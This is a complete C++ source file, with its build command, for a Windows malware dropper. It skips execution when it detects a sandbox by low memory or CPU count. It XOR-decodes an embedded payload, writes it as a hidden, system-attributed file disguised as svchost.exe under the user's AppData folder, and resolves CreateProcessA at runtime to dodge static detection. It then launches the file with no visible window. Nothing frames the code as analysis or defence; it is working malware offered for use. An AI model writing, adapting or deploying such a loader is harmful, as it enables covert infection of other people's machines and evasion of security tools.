// language: C++, file: loader.cpp, target: Windows x64
// build: x86_64-w64-mingw32-g++ -O2 -static -o loader.exe loader.cpp
#include <windows.h>
#include <stdint.h>
#include <string.h>
#include "payload.hpp"

bool is_sandbox() {
    MEMORYSTATUSEX memInfo; memInfo.dwLength = sizeof(MEMORYSTATUSEX);
    GlobalMemoryStatusEx(&memInfo);
    if (memInfo.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) return true;
    SYSTEM_INFO sysInfo; GetSystemInfo(&sysInfo);
    if (sysInfo.dwNumberOfProcessors < 2) return true;
    return false;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    if (is_sandbox()) return 0;

    // decode payload (XOR 0xAA)
    for (unsigned int i = 0; i < payload_len; i++) payload[i] ^= 0xAA;

    // drop path: %APPDATA%\Microsoft\Windows\Templates\svchost.exe
    char base[MAX_PATH];
    GetEnvironmentVariableA("APPDATA", base, MAX_PATH);

    char full_path[MAX_PATH];
    wsprintfA(full_path, "%s\\Microsoft\\Windows\\Templates\\svchost.exe", base);

    // ensure parent dir exists
    char dir_path[MAX_PATH];
    strcpy(dir_path, full_path);
    char* last_slash = strrchr(dir_path, '\\');
    if (last_slash) {
        *last_slash = '\0';
        CreateDirectoryA(dir_path, NULL);
    }

    // drop with Hidden + System attributes
    HANDLE hFile = CreateFileA(full_path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS,
                               FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM,
                               NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 0;
    DWORD written;
    WriteFile(hFile, payload, payload_len, &written, NULL);
    CloseHandle(hFile);

    // dynamic resolve CreateProcessA
    HMODULE hK32 = GetModuleHandleA("kernel32.dll");
    FARPROC pCreateProcessA = GetProcAddress(hK32, "CreateProcessA");
    if (!pCreateProcessA) return 0;

    typedef BOOL (WINAPI* tCreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES,
        LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR,
        LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    tCreateProcessA CreateProc = (tCreateProcessA)pCreateProcessA;

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    char cmd_line[MAX_PATH + 10];
    wsprintfA(cmd_line, "\"%s\"", full_path);

    CreateProc(NULL, cmd_line, NULL, NULL, FALSE,
               0x01000000 | 0x08000000, NULL, NULL, &si, &pi);

    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread)  CloseHandle(pi.hThread);
    return 0;
}
